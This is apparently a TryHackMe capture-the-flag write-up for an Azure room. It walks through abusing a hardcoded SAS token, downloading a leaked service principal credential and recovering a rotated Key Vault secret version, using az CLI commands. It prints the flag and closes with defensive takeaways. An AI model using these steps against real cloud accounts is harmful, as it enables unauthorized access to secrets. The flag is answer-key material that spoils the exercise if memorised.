# HACKER HOLIDAYS: CryptoCabana

**Platform:** TryHackMe — Hacker Holidays 2026 | **Published:** Aug 9, 2026

## Challenge

"He never signed the transfer. The place he stashed his secret wasn't as sealed as promised." An Azure cloud infrastructure room.

## Solution

Reviewing the site's `app.js` reveals a hardcoded Azure Storage SAS token:

```js
const STORAGE_ACCOUNT = "cryptocabanaf5scjagc";
const BACKUPS_CONTAINER = "backups";
const BACKUP_SAS = "?sv=...&ss=b&srt=sco&sp=rl&se=2099-12-31T23:59:59Z&...";
```

Decoding the SAS parameters shows `sp=rl` — read and list permissions scoped to the storage account's blob service (`ss=b`), service/container/object level (`srt=sco`) — enough to enumerate everything in the account:

```bash
az storage container list --account-name cryptocabanaf5scjagc --sas-token "..."
# $web  backups  vault
```

A `vault` container exists but wasn't referenced anywhere in the app — worth a look:

```bash
az storage blob list --account-name cryptocabanaf5scjagc --container-name vault --sas-token "..."
# backup-service-account.json
# seed_phrase.txt
```

Downloading both:

- `seed_phrase.txt` — a red herring/decoy phrase.
- `backup-service-account.json` — a full Azure service principal credential (`client_id`, `client_secret`, `tenant_id`) with a note reading *"Rotate this if it ever leaves the vault."*

Logging in as that service principal and listing the linked Key Vault's secrets:

```bash
az login --service-principal -u CLIENT_ID -p CLIENT_SECRET --tenant TENANT_ID
az keyvault secret list --vault-name ccabana-kv-f5scjagc -o table
# key-shard-1  key-shard-2  key-shard-3  master-key
```

`master-key` is denied via RBAC, but the three key-shards are readable — except `key-shard-2`'s *current* value is a taunt ("Rotated this after IT flagged it -- old value should still be recoverable if you know where to look"). Key Vault keeps prior versions, though, and listing them turns up an older version of `key-shard-2` that's still fetchable:

```bash
az keyvault secret list-versions --vault-name ccabana-kv-f5scjagc --name key-shard-2
az keyvault secret show --id ".../key-shard-2/OLD_VERSION_ID" --query value
```

Concatenating the three shards reconstructs the flag.

## Flag

```
THM{n0t_ur_k3ys_n0t_ur_c01ns!}
```

## Key Takeaways

- A SAS token hardcoded in client-side JS is effectively a public credential — treat any `sp=` permission scope in it as something an attacker will actually use.
- "Rotating" a secret doesn't help if the storage backend (Key Vault, in this case) still serves up prior versions to anyone with list/read access.
- Service-principal credentials sitting in a storage blob, even in a container nobody links to, are still reachable once list/read access to the account is available — obscurity isn't access control.
